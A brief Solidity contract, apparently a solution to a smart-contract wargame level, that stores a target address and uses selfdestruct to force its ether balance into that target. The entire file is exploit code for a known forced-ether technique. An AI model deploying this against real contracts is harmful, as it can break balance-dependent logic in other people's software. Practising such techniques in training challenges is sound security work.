// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract ForceHack{

    address target;

    constructor(address _target) payable {
        target = _target;
    }

    function attack() external{
        selfdestruct(payable(target));
    }
}